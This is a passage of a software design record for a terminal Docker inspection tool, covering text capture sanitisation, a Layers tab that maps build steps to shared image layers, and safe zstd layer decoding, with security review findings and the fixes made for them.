The tasks asked for `Y1–Y6`. `Y1–Y15` are the fourteenth round's (compose), and the code cites
them (`declared.go`: "Y1–Y9"). Reusing the letters would make every such citation ambiguous.
`PC` (pane capture) was free.

### PC8 — Decided: tables and events at their natural width, not at 4,096

D2 runs table and event builders at a 4,096-cell capture width. Two things in the code made
that a cut, not a bound: `processTable` caps every column but the last at 24 cells (a long user
name, a `STIME` of another locale), and a Java classpath is routinely longer than 4,096. So
`processTable` is now `processLayout(list, w, capW)`; the screen calls it with `(w, 24)` as
before, and a capture with `(0, 0)` — every column as wide as its widest cell, lines ending where
their text does (`processTableWhole`). `eventText` is now `fit(eventLine(…), w)`; a capture
writes `eventLine`. Neither change alters a drawn frame (the existing Processes and Events tests
pass unchanged).

**Cost:** D2's "no width, builder unchanged" was rejected for the builders as they were; they
are changed by one parameter and one split. `TestCaptureProcessesKeepsEveryCellWhole` and
`TestCaptureEventsHoldsEveryEventWhole` assert no `…` anywhere.

### PC9 — Decided: which control characters leave the desk

The spec says a capture keeps "control characters included" and, in the same breath, that the
file holds "no escape sequence". Read together with the desk's own rule (ED1: a daemon's text
is drawn as text), decided: **what the desk draws is what is written** — and what the desk draws
for a control character is its visible escape (`\x07`, `\n`, `\x1b` from `escape.Name`, the
reader's inert preview, `live.Sanitize`'s logs). Those stay, byte for byte. What `capture.Plain`
removes is everything that could act on a terminal when the file is later printed: every escape
sequence (CSI, OSC to BEL or ST, DCS/SOS/PM/APC, the short escapes; an unterminated one to the
end of the line; an OSC ended by the C1 string terminator U+009C too), a lone ESC, the C0
controls but the tab, DEL, and the C1 controls (the 8-bit CSI U+009B among them). A character
that draws nothing and reorders what is around it — a format character such as U+202E, a line or
paragraph separator, `escape.Reorders`' set — is written as its visible escape, `\uNNNN`, as a
name is (D8). Invalid UTF-8 becomes U+FFFD. In practice every source is already
sanitised or escaped before `Plain` sees it; `Plain` is the second wall, not the first.

**Considered:** writing the ring's bytes untouched. Log lines keep SGR colour on purpose
(`live.Sanitize`), and a file of them `cat`-ed into another terminal would paint it — the kind of
text-acting-on-a-terminal the desk refuses on screen.

The spec's sentence "control characters included" is reworded in the change's delta to say
this: the daemon's values are kept, and a control character is kept as the desk shows it.

**Cost:** a log line with a right-to-left override reads differently in the file
(`\u202eevil`) than in the Logs tab, which draws it raw; and a zero-width joiner in an emoji
sequence is written as `\u200d`. The file is the one place where a misleading line could be read
later, out of context, in an editor that honours the override. `TestCaptureOfHostileLogIsInert`
and the e2e test plant an OSC 52 clipboard write, an OSC title, a screen clear, an 8-bit CSI,
BEL, CR and a bidirectional override and isolate, and find none of them raw.

### PC10 — Decided: Info is captured from its builder

Task 3.1 says `m.info1.lines`. That field is set while the tab is drawn, so it can be a frame
old or empty if the tab was never drawn at the current highlight. `captureInfo` calls
`m.infoLines()`, which is what `info1` is set from — the same lines, current.

### PC11 — Decided: what "nothing held" is, pane by pane

Each refusal is one sentence beginning `Nothing to save:` (a write that fails after consent
says `Not saved:`, PC5), and nothing opens:

| Pane | Nothing held when |
| --- | --- |
| Inspect | the document for the highlighted object has not arrived (or the inspect failed: the reason is in the sentence), or it does not parse |
| Logs | the stream is not the highlighted container's (`opening log stream…`), or no line has arrived |
| Processes | no snapshot for this container is held (not running, loading, failed) |
| Changes | the container's reference is not known yet, or the two images are still being read. A pair that is refused ("nothing to compare", and why) **is** held: the tab's answer is the sentence, and it is captured |
| Declared | `Enter` has not compared the file yet, or the read is running |
| Jobs | there is no job, or the highlighted one has no log, status or error yet |
| reader | the file is still being read, was not read, or is not text |

Info and Events always hold something once a row or an event exists.

### PC12 — Decided: the Events capture is the ring, not the held snapshot

When the Events pane is held, it draws a snapshot of the ring taken at the hold. "Every event
the pane holds" is read as the ring — what the pane would show on resume — so a hold does not
hide newer events from the file. The header says how many are held and the ring's bound
(1,000).

### PC13 — Found: the Jobs list carries no output

`jobs.Manager.List` returns each job without its log; the output viewer reads `Get`. The first
build captured from `List` and refused every job as "no output yet" —
`TestCaptureJobOutputIsWhatTheViewerShows` found it. `captureJob` reads `Get`.

### PC14 — Decided: the prefilled object for a job and for a file

The spec names the object "the highlighted object's name". For a job that is its target
(`docker-desk-output-<target>-…`; its title when it has none); for the reader, the file's base
name (`docker-desk-file-nginx.conf-…`) — the container is in the header. Both go through
`report.Slug`, so a name the container chose cannot reach a `/`, a `..` or a control
character in the path.

### PC15 — Decided: the header ends at the first lone `#`

The header is `#` lines and then a line that is only `#`. Header values pass through `Plain`
and have any line break made a space, so no value can end the header or start the body. A body
line — a log line — may itself begin with `#`, and a log line `#` followed by `# pane: Inspect`
looks like a second header; the header's last fact says it ends at the first line that is only
`#`, and everything after that is the pane's text. The body is not escaped for it: it is the
daemon's text, kept as it is (PC3).

### PC16 — An independent review, before calling it done

As B30 and ED15 did, the change was reviewed by a separate pass that was given the code and the
spec, not this record, and asked for terminal bytes in the file, paths, unescaped text on
screen, consent and requests, builder correctness and header forging. It found no
vulnerability. What it found, and what was done:

| # | Finding | What was done |
| --- | --- | --- |
| 1 | Low: a text capture kept format characters (U+202E, U+2066, U+2028) raw, while the JSON capture and `escape.Name` escape them | written as `\uNNNN` (PC9); `TestTextIsPlainAndTrimmed`, `TestCaptureOfHostileLogIsInert` |
| 2 | Nit: an OSC ended by the C1 string terminator (U+009C) was not seen to end, and the rest of the line was dropped | it ends there (`TestTextIsPlainAndTrimmed`, "osc ended by c1 st"). The same input is cut earlier, at ingestion, by `live.Sanitize`, which predates the round and is left as it is |
| 3 | Nit: with a filter, the matches were taken from the ring again after the lines were read; a line evicted in between made "N of M match" undercount | the lines read are matched directly, by the same `search.Contains` the pane's filter uses, and the scrolled-out count is the one `Read` returned |
| 4 | Nit: a body line beginning with `#` can look like a header line | the header says where it ends (PC15) |
| 5 | Nit: the spec says "control characters included" where the code removes them | the delta's wording is aligned (PC9) |

Nothing was found on paths (the writer, `Slug` and the constant kinds), on unescaped text in
the dialog or the status line, or on consent and requests.

### PC17 — Round twenty-nine: what was run

See docs/TESTING.md, round twenty-nine, for the tests, the commands and their results —
including the tests that fail on this machine before and after the change, and why.


## Round thirty — the Layers tab

OpenSpec change `add-layers-tab` (new capability `image-layers`; `text-capture` modified). The
instruction for the round: apply the change as written, working autonomously — "where you would
ask, decide and record" — and test and validate it as QA and as a security engineer would;
vulnerable code is not accepted. The change's design D1–D11 is implemented as LY1–LY11 below,
as written; LY12 onward are what had to be decided or was found while building it.

The gap it closes: the desk could say what an image contains, what it costs and how it differs
from another build, and not what the build did, step by step, or which other image holds the
layer a step made.

### LY1 — A step is the row, not a layer

**Decided:** one row per entry of the image's history, oldest first, the entries that made no
layer included and marked `config`. The layer a step made is a column.

**Considered:** one row per layer — it loses `ENV`, `CMD`, `LABEL` and `ARG`, which are 11 of
`nginx:latest`'s 18 entries on this machine, and cannot answer "what did the build do" for
them. Two lists, layers and config steps — two cursors and two orders for one build.

**Cost:** the rows are bound again when the exact list arrives (LY3), and a config-only row has
no size, no files and no holders to show.

### LY2 — A cursor list with a block under it, not a text view

**Decided:** Findings' shape — rows above, the highlighted row's facts below, the list
scrolling under a cursor. `tabView()` is untouched, so the tab has no `/` find.

**Considered:** a text view like Changes, which would get find and `W` for free — each step
then takes four or five lines, 26 layers become 130, and the sharing column, the thing to scan
for, is gone. A section per step inside Findings — Findings lists rule results in a chosen
order, not a build.

**Cost:** a cursor, an offset and a list height to keep, and a `W` builder that is not the
drawn rows (LY9).

### LY3 — The archive's history is the authority; the daemon's is a labelled fallback

**Decided:** when the image has been analysed and its config has a history, the steps are
`Report.Steps`, where `empty_layer` says which made a layer. Before that they are the daemon's
history, and an entry is bound to a layer only when exactly as many entries carry a non-zero
size as the image has layers; otherwise every row's layer is `?` and the header says why, and
that the archive's history would say. The daemon's `EmptyLayer` is never consulted — the
engine wrapper does not even decode it.

**Considered:** trusting `EmptyLayer` — on this machine's Docker 29.10 engine it is false on
all 18 entries of a 7-layer image. Drawing nothing until the archive is read — blank until
consent on a large remote image, and blank for ever where the archive cannot be read. A
second, small request for the config alone — there is no such endpoint; `GET /images/get` is
the whole archive.

**Cost:** until the archive arrives the binding is a count, and the tab has to say which list
it shows. The header line does, in every state.

### LY4 — Sharing is by layer content, not by chain

**Decided:** a layer is held by another image when that image has a layer with the same diff
ID, at any depth. The image itself never counts; an image holding the diff ID several times
counts once (`space.Index.ContentHolders`, `ContentSharers`).

**The evidence:** the empty layer. Its diff ID sits at five depths inside one 26-layer image
on this machine, so chain IDs make it five unrelated layers; its blob is nevertheless the
whole of that image's `SharedSize`, 34 bytes. Run read-only against the real engine
(`TestRealDaemonLayersReadOnly`), that image shares **five layers by content and nothing by
chain**; over all 11 images, 6 share a layer by chain and 7 by content.

**Considered:** chain IDs, as Space uses — they find nothing shared for exactly that image.
Both identities in two columns — two answers to one word. Detecting the store and choosing —
the API does not promise a store name on every platform, and "do I build on the same content"
has one answer whatever the store.

**Cost:** Space counts bytes and this tab counts content, so the two can name different sets.
`disk-space` is untouched — `Diffs` is read by nothing in the byte accounting, and
`TestDiffsDoNotChangeTheByteAccounting` holds it there — and the README says how the two
differ.

### LY5 — The engine-wide read is a key, one job, one cache

**Decided:** opening the tab reads the highlighted image's layers (one inspect, one history).
`s` reads every other listed image the cache lacks, as one cancellable job; the summary line
states the count before it is pressed and the status line when it is.

**Considered:** starting it on open, as Space does — Space is the accounting view; this is one
image's tab, and on a 412-image remote engine the operator did not ask for 824 requests. A
count threshold above which the key is required — a threshold that exists to hide a cost is
worse than a line that states it.

**Cost:** one keypress the first time in a session before any holder is shown.

### LY6 — The report keeps every step

**Decided:** `forensics.Report` gains `Steps []Step` — the masked instruction, the config's
`empty_layer`, the layer made (0 when none, or when nothing binds) — filled in the loop that
already built `Instructions`, from the same array, by the same `cleanInstruction`. A layer's
instruction is now copied from its step, so the two cannot differ.

**Considered:** rebuilding the list in the UI from the daemon's history — it cannot be exact
(LY3). Keeping the raw config in the report and masking in the UI — secret-shaped text in a
second place under a second rule.

**Cost:** the report grows by a slice of tens of entries, and a reader of `Report` must know
`Instructions` and `Steps` describe one array. `report/collect.Image` maps fields by name and
does not map this one; `TestExportedImageReportHasNoStepList` proves no exported format
carries a config-only step, and no golden file changed.

### LY7 — Two byte figures, each named

**Decided:** the row shows the daemon's history size for the step — the number `docker
history` shows, and the one there is before the archive is read. The block adds the archive's
two: the bytes the layer's files hold, and the bytes the archive stores. The summary names the
source of the sizes it adds up.

**Considered:** the archive's stored bytes in the row — the column would change meaning when
the analysis arrives. One figure — `nginx` states 243 MB while its history sizes add to 177 MB;
one number hides that.

**Cost:** three numbers that are not one unit. The tab never adds two of them together.

### LY8 — Appended after Upstream

**Decided:** `Info, Inspect, Findings, Upstream, Layers`. No tab moved.

**Considered:** after Info — the cheap structural view first reads better, and moves three
tabs under every operator's `[`/`]` count.

**Cost:** at 80 columns the strip collapses to `[Layers] 5/5`; `[` from Info reaches it in one
key, which the README says.

### LY9 — `W` writes the build, and no new report class

**Decided:** `W` writes every step with its block, at the page's width, as a text capture
under the text-capture rules (kind `layers`). It is built from the tab's facts, not from the
drawn rows: the same bytes at 80 and 200 columns, scrolled or not, wherever the cursor is.

**Considered:** extending the JSON image report with steps and holders — a schema change and a
version question for what one text file already carries. No capture — this would be the one
computed view that cannot be kept.

**Cost:** a second layout of the same facts; `TestCaptureLayersIsTheWholeBuildAtAnyWidth`
holds the two together.

### LY10 — One layer cache, owned by the desk

**Decided:** `layerInfo` and the per-image map left `spaceState` for `Model.lc`
(`layercache.go`). The Space job and the Layers read share the fetch loop (`readLayers`) and
the cache; each tells the other what it is already reading, so an image is asked once per
session whichever view asked. The cache is the focused daemon's: a focus change rebuilds the
model and drops it.

**Considered:** a second cache in the tab — two views in one session would double the requests
to the same engine. The tab using only what happens to be cached — LY14.

**Cost:** a refactor of the Space job. Its tests pass unchanged, and
`TestSpaceOpenedTwiceReadsNoLayersAgain` and `TestLayersTabUsesWhatSpaceRead` hold the sharing.

### LY11 — What the tab refuses to say

- that a layer's bytes are stored once: that is Space's claim, and it depends on the store;
- that a holder set is complete when some image was not read: `at least`, with the count;
- that a step made a layer, from a count it cannot trust; and a raw `created_by`, ever;
- that a config-only step is "empty": the block says it changed the image's configuration and
  not its files, which is what `empty_layer` means.

**Cost:** more words on screen than a number would take. Each is one line.

### LY12 — Decided: which columns go, and in which order

Task 4.4 lists "the instruction, the layer, the size, the holders count, with the columns
dropped in that order"; the spec's scenario says that at 60 cells "the files and size columns
may be dropped, the instruction stays". Read literally the task drops the instruction first,
which the spec forbids. **Decided:** the task's list is the order of what is kept. The files
column needs 100 cells, the size 72; the layer and the instruction are always drawn, and the
holders column — four cells, and the question the tab exists for — is drawn whenever the
holders are known. So at 120: everything; at 80: no files; at 60: neither files nor size.
The widths are the pane's, not the terminal's: a 120-column terminal gives the Details pane
60 cells. **Cost:** at the common 120-column layout the row is the short form, and the block
carries the figures.

### LY13 — Decided: `at least` governs the holders, not the own bytes

The spec's incomplete-read scenario says "the holders and the own figure are stated as `at
least`". The holders are a lower bound when an image was not read. The bytes of the layers no
other image holds are not: an unread image can only move a layer out of that set, so that
figure is an upper bound, and "at least 126 MB" would be false. **Decided:** the sentence
begins `at least N of M layers are held by another image here`, the own figure follows as what
the other layers hold `at most`, and the line ends with how many images were not read and that
a layer may have more holders. **Cost:** the wording departs from the scenario's letter to keep its
requirement, "nothing is claimed that is not known". Flagged to the owner in the round's
summary.

### LY14 — Decided: a partial read shows no holders at all

Two different things can be missing: an image never asked (not read yet, or the read was
cancelled) and an image asked that could not answer. **Decided:** while any listed image has
never been asked, no holder is shown anywhere — the summary says the holders are not known
and names `s` — because a partial set drawn as the answer is worse than none (the design's
reason for LY10). Once every image has been asked, the ones that failed make the figures `at
least`. A new image appearing after a complete read puts the tab back to "not known", with a
count of one. **Cost:** a cancelled read of 400 images shows nothing for the 399 it did read
until `s` finishes the rest; they are not read again.

### LY15 — Decided: the daemon's `created_by` is masked where it is stored

D11 says the masked form is the only form. Masking at draw time would leave the raw string —
which can hold a sealed build argument's value — in the cache, one mistake away from a view, a
job log or a capture. **Decided:** `newLayerInfo` passes every history entry through
`forensics.Instruction` (argument values left out, secret-shaped text masked, control
characters escaped) and keeps only that; the engine's raw answer is dropped when the function
returns. A daemon's history is cut at 2,000 entries, and the header says so if it was.
**Cost:** nothing in the desk can show the raw instruction even where that would be harmless.
`TestLayersNeverHoldTheDaemonsRawInstruction` checks the cache, the frame, the capture, the
jobs and the status line.

### LY16 — Found and decided: an archive that is not of the daemon's layers

The sandbox's `shop/api:dev` is listed by the fake with six layers while its archive holds
four — a property of the demo seed, older than this round. Laying that report over the
daemon's list would bind steps to layers they did not make. **Decided:** a report is used only
when it has as many layers as the daemon's inspect names and the same diff ID wherever the
archive's layer could be hashed; otherwise nothing of it is drawn, and one line says the
archive that was analysed is of other layers. **Cost:** an archive with one unhashable layer
is matched on the others alone.

### LY17 — Decided: the pane names what fits; the file names everyone

The spec asks for `+N more` when the holders do not fit the pane. **Decided:** in the block
the holders are one line — as many names as it holds, then `+N more` — and likewise the
findings on the layer. The capture is not bound by a pane: it names every holder and every
finding, wrapped at the page's width. **Cost:** the file's line for a base layer held by 400
images is long. It is the point of keeping the file.

### LY18 — Decided: the count rule is the spec's, stricter than Space's

`space.LayerSizes` and `changes.MapHistory` also accept a history with exactly as many entries
as layers ("every entry made one"). The spec names one rule — as many entries with a non-zero
size as layers — and the tab uses only that for binding. **Cost:** an image whose every step
made a layer, one of them holding nothing, is not bound until its archive is read.

### LY19 — Decided: the sandbox's two images are behind `-layers`

`scripts/cli-crosscheck.sh` pins the default sandbox's image count and totals (`Images 19 11
3.562GB`), and the demo's figures are pinned by many tests. **Decided:** `SeedLayers` is
separate from `SeedDemo`, as `SeedChanges` is; `fake-dockerd -layers` adds it and `make
sandbox` passes the flag. The fake reports a fixture's own history now, entries that made no
layer included, with size 0 for a layer that holds nothing — so the sandbox's history does not
bind by counting, and the `?` rows and their reason can be seen without a real engine.
**Cost:** `make crosscheck` does not exercise the two new images.

### LY20 — Decided: the highlighted image's read is a command, and is not retried by a frame

One inspect and one history request do not need a job in the Jobs pane; the read is a
`tea.Cmd` with a 20-second bound, dropped by generation if the daemon changed. If it fails,
the tab says why and waits: `s` reads it again, as the spec says. A frame never does — a
daemon that refuses would be asked 200 times a second. **Cost:** a transient failure stays on
screen until `s`.

### LY21 — Found: on this engine the count binds everywhere

The proposal's Why reads as if the daemon's history could not bind steps to layers. What
cannot be trusted is `EmptyLayer`. The sizes do bind here: read-only against the real engine,
all 11 images have exactly as many sized entries as layers — the containerd store gives even
the empty layer a size. The refusal (LY3) is therefore reached on this machine only in the
sandbox, which models a store that reports 0 for a layer holding nothing. It stays, because
the rule must not guess on the engine where it would be wrong. **Cost:** the `?` state is
proven by the fake alone.

### LY22 — Decided: head lines wrap to two rows, and the block takes only what it needs

The first layout cut each head line to one row; in the 60-cell pane of an 80- or 120-column
terminal that hid the key that reads the holders, and the consent sentence's `Enter`.
**Decided:** in a pane of 16 rows or more a head line may take two rows; each sentence leads
with the fact and the key and ends with its sources, so what is cut is the least needed; in a
pane under 12 rows only the summary and the line that asks for something are kept. The block
takes the rows its facts need, up to a little under half the pane, and the list has the rest.
**Cost:** in the 7-row pane of an 80×24 terminal the block shows three facts; `W` writes all.

### LY23 — An independent review, before calling it done

As PC16 and ED15 did, the change was read by a separate pass that was given the code and the
spec, not this record, and asked for unescaped or unmasked text on any surface, requests other
than GET, claims without evidence, index and overflow faults under a hostile daemon, races and
lifecycle, and scenarios no test holds. **It found no vulnerability**: every instruction is
masked where it is stored, every name, digest, error and host is escaped where it is drawn,
the job's words are the desk's, the file's name goes through `report.Slug`, and the tab calls
nothing but `ImageLayers` and the existing `SaveImage`. What it found, and what was done:

| # | Finding | What was done |
| --- | --- | --- |
| 1 | Low: a history whose every entry is `empty_layer`, over an image that has layers, was called exact and bound | bound only when there is no layer either; otherwise the reason is given (`TestLayersReviewFindingsStayFixed`) |
| 2 | Low: a history cut at 2,000 entries was still counted from, and one of exactly 2,000 was called cut | the cut is recorded where it happens, and a cut history never binds (`TestLayersSizesNeedAnAgreeingHistory`) |
| 3 | Low: on an incomplete read the own-bytes figure was stated unqualified | it says `at most` (LY13); the test now asserts both bounds |
| 4 | Low: a failed read from the job could replace layers the image's own read had just stored, and `s` could ask again for an image already on its way | a failure never replaces a held entry; `s` and the Space job skip an image whose own read is in flight |
| 5 | Low: where no step names a layer, the summary counted held layers and nothing said which, or who holds them | one line names the held layers by number with their holders, on screen and whole in the file |
| 6 | Low: the daemon's sizes were laid on the archive's steps whenever the two lists were as long; a size on an `empty_layer` step was dropped silently and a negative one added up | the lists must agree — no size on a config-only step, none negative — or the sizes come from the count or the archive |
| 7 | Low: the line before `s` counted the images never asked, while `s` also reads those that failed | it counts both |
| 8 | Low: after a daemon switch the layer read went on asking the previous daemon for a cache already dropped | the switch cancels it. The Space job has the same habit and predates the round; left as it is |
| 9 | Nit: Layers binds by the spec's one rule where Space also accepts "every entry made a layer" | LY18; kept |
| 10 | Nit: an own read of an image removed later stays cached until the next read or account | bounded by the images highlighted in a session; kept |
| — | Unconfirmed: a layer's `Unreadable` reason is drawn as the analysis wrote it | traced: it is the desk's own sentence or Go's `archive/tar` error, neither carrying archive text, and the exported report already writes it as it is. Escaping it again would double the escapes of text that is text. Left |

Scenarios it named as held by no test, and still not: the digest that does *not* match the
config, and a layer the manifest lists and the archive lacks, are drawn by code that no UI
test reaches; the stale answer of an own read after a daemon switch is dropped by generation,
by inspection only.

### LY24 — Round thirty: what was run

See docs/TESTING.md, round thirty. Unlike round twenty-nine, a real daemon was read in this
round, and only read: see there for exactly what was asked of it.

## Round thirty-one — reading zstd layers

OpenSpec change `read-zstd-layers` (no new capability; `image-findings`, `files-explorer`,
`image-packages`, `image-layers` and `image-changes` modified). The instruction for the round:
apply the change as written, working autonomously — "where you would ask, decide and record" —
and test and validate it as QA and as a security engineer would; vulnerable code is not
accepted. The change's design D1–D7 is implemented as ZS1–ZS7 below; ZS8 onward are what had to
be decided or was found while building it. F13 and V6 are revised where they stand.

The gap it closes: images built with `compression=zstd` are common now, and for each of their
layers the desk said only that it could not be read — no tree, no installed packages, no
content findings, and a refused comparison.

### ZS1 — One dependency: `github.com/klauspost/compress/zstd`

**Decided (D1):** the archive walk decodes zstd with `github.com/klauspost/compress` v1.20.5,
the decoder containerd and the Docker daemon use for the same media type. Pure Go, no cgo, no
new transitive module. This reverses F13's "zstd layers are not walked", which rested on a
no-dependency rule the first request set; the project has since taken a dependency where the
standard library cannot do the job (Y2), and this is the second such case, recorded as one.

**Alternatives rejected:** shelling out to `zstd` (a binary the desk does not control, and a
temporary stream); a decoder written here (large, and the wrong place to be original on
untrusted bytes); going on refusing zstd.

**Cost:** 262 kB in the binary (13,897,993 → 14,160,137 bytes, +1.9%), and a third-party
decoder in the path of untrusted bytes. What was read of it before trusting it: the
single-stream path (`nextBlockSync`), the frame header checks, the history ring's size, and
that its `println` and `printf` are compiled out (`debug` is a constant `false`) — a decoder
that wrote to stderr would tear the screen.

### ZS2 — One decoder an archive, one goroutine, a window of at most 64 MiB

**Decided (D2):** `zstd.NewReader` with `WithDecoderConcurrency(1)`, `WithDecoderLowmem(true)`
and `WithDecoderMaxWindow(Limits.ZstdWindow)`; the default bound is 64 MiB. With one
decoder the library decodes on the caller's goroutine and starts none of its own, and its
history buffer is the window plus two blocks (about 260 kB more).

**Decided beyond the design, after the review (ZS9):** the design says one decoder per layer;
the desk keeps one for the whole archive, reset for each zstd blob and closed when the analysis
ends. A decoder of its own for each blob allocates its window afresh, and a blob is whatever
starts with the magic: 300 blobs of nine bytes, each declaring 64 MiB, made the first version
allocate 20 GB for 308 kB of archive — never more than two or three windows live, but a window
of garbage for every kilobyte read. Reset keeps the buffer. A decoder that panicked is dropped,
not reused.

`Limits.ZstdWindow` of zero or less takes the default, as the Files bounds do, so a caller that
sets other bounds keeps reading zstd; a value outside the decoder's range (1 KiB to 512 MiB) is
brought into it, so that building the decoder cannot fail on a caller's number.

**Found:** 64 MiB is below what the reference tool itself accepts by default (128 MiB,
`--long=27`). BuildKit, containerd and the Docker daemon compress with this same library,
whose levels set a window of 4 or 8 MiB, so the bound refuses none of their layers; a layer
recompressed by hand with `zstd --long=27` or above is refused, with the reason. Read against
streams the reference `zstd` 1.5.5 wrote: levels 1, 3 and 19, `--no-check` and multithreaded
frames are read; `--long=27` and `--long=31` are refused in the window's sentence. **Cost:**
that refusal. The bound is one number.

### ZS3 — Why a layer was not decoded is said by the desk, from the error's identity

**Decided (D3):** the decoder sits behind a reader that keeps the first failure that is not
the stream's end. The failure surfaces inside the tar walk, which knows only that its input
broke off; the layer asks the reader afterwards, and the reader's account wins:

- `the layer's zstd stream needs a window above the 67.1MB the desk allows` — the bound, in
  the desk's own size format;
- `the layer is marked zstd but does not decompress` — every other failure;
- the tar's own sentence, when the stream decoded and what it decoded to is not a tar.

It is asked after the tar's padding has been drained too, because a frame that fails its
checksum fails on its last block, which can lie after the tar's end.

**Decided beyond the design:** the window sentence is given for `zstd.ErrDecoderSizeExceeded`
as well as `ErrWindowSizeExceeded`. A frame of one segment has no window field — its content
size is its window — and the single-stream decoder answers one above the bound with the
former. Matching only the design's error would have called such a frame "does not decompress".

**Found by the review (ZS9), and fixed:** the library also returns `ErrWindowSizeExceeded` for
a block that claims more than its own frame's window, which is damage, not a large window; the
first version said of such a stream that it needed a window above 64 MiB, of a frame that
declared one kilobyte. The error alone cannot tell the two apart, so the header is read again:
the reader keeps the last eighteen bytes the decoder took — the longest a frame header can be
— and the window sentence is given only when those bytes end in a frame header that asks for
more than the bound. The decoder reads a header in exact pieces and stops there when it refuses
one, so the header is the last thing it took, for the first frame and for any after it.
Otherwise the layer "does not decompress", which is never false.

No text of a library error is copied: errors are matched with `errors.Is` and the reader's
errors reach the tar walk only as a broken read, which it words itself. A test holds every
reason against a list of the library's phrases.

### ZS4 — Cancellation is looked at on the decoded side, and a decoder fault costs one layer

**Decided beyond the design:** two properties gzip did not need spelling out.

A few bytes of zstd decode to megabytes, so the archive's own reader — where cancellation was
checked — may not be asked for a long while. The decoded reader checks the context before
every read, and a cancelled read is never recorded as a failure of the stream: a cancelled
analysis ends as cancelled, not as a report with an unread layer.

The decoder reads bytes nobody vouches for. `Analyse` already turns a panic into a failed
analysis in the desk's words; the decoded reader turns a panic inside the decoder into that
one layer's failure instead, so the other layers are still read, and keeps nothing of what
the panic said. No input was found that makes the decoder panic; the test forces one.

Only the decoder's own panic is taken this way. One raised beneath it — by the archive's
reader, or the progress callback it calls — passes through and fails the analysis, as it does
for a gzip layer: the first version caught those too (ZS9), and then read on from a stream it
had lost its place in.

### ZS5 — The diff ID is the decompressed tar's; the blob sniff knows skippable frames

**Decided (D4, D5):** the decoded stream is teed into the existing diff hash exactly as the
gzip stream is, padding included, so a zstd layer verifies against `rootfs.diff_ids` and its
content size is the tar's. `Compression` stays `zstd`, and Layers labels the stored bytes
with it. A blob is taken for zstd when it begins with the data-frame magic or with any of the
sixteen skippable-frame magics (`0x184D2A50`–`0x184D2A5F`); the decoder passes over such
frames wherever they are, which is also where zstd:chunked keeps its table of contents.

**Known:** LZ4 uses the same skippable magic. An LZ4 blob that began with one would be taken
for zstd and reported as not decompressing — which is true of it for this desk, and matters
only if a manifest lists it as a layer.

### ZS6 — What a layer decompresses to is not bounded; nothing of it is held

**Decided (D2), with its cost stated:** there is no limit on the decoded size, and
`WithDecoderMaxMemory` is not used. A layer may honestly be large, and honestly compress very
well: a preallocated file of zeros is thirty thousand to one, the same ratio a hostile layer
would have, so a ratio cannot tell them apart.

What protects the desk is that the decoded bytes are hashed and walked as they pass and never
kept: 256 MiB decoded from 8 kB allocates under 32 MiB in all, and a test holds that.
**Cost:** time. A run-length block turns four bytes into 128 KiB, so a small hostile layer
can keep one core busy for as long as its size allows — gzip had this too, at a thousand to
one. The job is a background job, `c` cancels it at once (ZS4), and the progress line counts
archive bytes, so it stands still meanwhile. An image whose layers were unpacked by the
daemon has already cost the daemon that much.

One thing is spared: a layer already known to be unread — its tar broke — is not decompressed
to its end, since no diff ID will be made of it. The stored bytes are still read and hashed.

This is the one place the round leaves a hostile image an effect, and it is left on purpose,
as the design decided. A budget on decoded bytes, or on the ratio, would end it and would
refuse honest layers of zeros; whether that trade is wanted is a decision for the project's
owner, not one to take inside a change whose design says otherwise. It is raised in the
round's report.

### ZS7 — The fixture writes real zstd, and the unread layer is a damaged one

**Decided (D6, D7):** `fixture.Layer.Zstd` writes a real stream with the library's encoder, as
a stream of windowed frames, the way BuildKit writes one; its diff ID is still computed from
the tar, so a test that sees `Verified` has seen decode and hash together. `fixture.Layer.Damaged`
is the layer the desk cannot read: the gzip media type, gzip's magic number, a compression
method gzip does not have, then the tar. Every test that used zstd to mean "unread" now uses
it, and each view gained a test of a zstd image that is read: forensics, the listing, the
package join, Files, Packages, Layers, Changes, and the fake daemon's export.

The window, the skippable frame and the streams that do not decode are tested on frames built
by hand — a six-byte header that asks for 128 MiB among them — not on the fixture, whose
streams are always good.

### ZS8 — The sandbox's zstd and damaged images have a seeder of their own

The design says the Changes and Layers seeders gain a readable zstd case and keep a damaged
one, "so both outcomes stay visible in the sandbox". `SeedChanges` does exactly that:
`zstd-svc` now has two zstd builds that compare, and `damaged-svc` is refused.

**Decided:** for images, the two — `acme/zstd-app:1`, the demo's package image with every
layer zstd, and `acme/damaged-app:1`, the same with its last layer damaged — are added by
`SeedCompressed`, which `fake-dockerd -layers` (and so `make sandbox`) calls beside
`SeedLayers`, not by `SeedLayers` itself. `SeedLayers` is what the Layers tests count against
("the layers of 17 other images", 18 histories); with two more images there, three Layers
tests failed on counts that are not about compression, and the recorded Layers screens would
have changed with them. The outcome the
design asks for is the same: both are in the sandbox. **Cost:** a test that wants them calls
a second seeder.

### ZS9 — An independent review, before calling it done

As LY23 did, the change was read by a separate pass that was given the code, the tests and the
spec — not this record — and asked to demonstrate, on untrusted bytes: memory beyond the
window, leaked goroutines, library or archive text in a report, a layer wrongly called read or
verified, a sniff that misfiles a blob, writes to the terminal from the library, unsafe integer
conversions, a `recover` that hides something, time without bound, and tests that pass with the
feature broken. It ran its probes as overlays, outside the tree. **It found no vulnerability
that breaks an invariant of the analysis**: the window is refused before it is allocated, for
windowed and one-segment frames alike; no goroutine is started; the library prints nothing; no
reader's error text reaches a reason; a truncated, trailing or failed-checksum stream is never
verified; cancellation took 12 µs inside a 128 GiB stream. What it found, and what was done:

| # | Finding | What was done |
| --- | --- | --- |
| 1 | Medium: decoded size, and so time, is bounded only by cancellation; 65 kB decoded to 2 GiB in 10.6 s, and a damaged tar was still decoded to its end | the design's choice (ZS6), kept and reported to the owner; the needless half is gone — an unread layer is no longer decompressed further |
| 2 | Low: three damaged frames with a 1 KiB window were said to need a window above 64 MiB | the refused header is read again (ZS3); `TestZstdWindowBoundIsSaid` holds two of the three, and a second frame above the bound |
| 3 | Low: a decoder per blob allocated a window per blob — 20 GB for 300 nine-byte blobs | one decoder an archive (ZS2); `TestZstdDecoderIsOnePerArchive` |
| 4 | Low: the `recover` also caught panics from beneath the decoder, and the analysis read on from a lost place | only the decoder's own (ZS4); `TestZstdDecoderFaultCostsOneLayer` |
| 5 | Low: the through-`Analyse` half of the cancellation test cancelled inside the first, uncompressed layer | it now cancels on the read that delivers a 32 kB stream of a gibibyte, and must end within a second |
| 6 | Nit: an uncompressed tar whose first entry is named `P*M\x18…` is taken for zstd | left: it was already so for a name that begins with gzip's or zstd's magic, the layer is reported unread and nothing is claimed of it; only a hostile image has such a name |
| 7 | Nit: two tests set `Zstd` without clearing `Gzip`, which wins, and did not assert the compression | both now clear it and assert it |

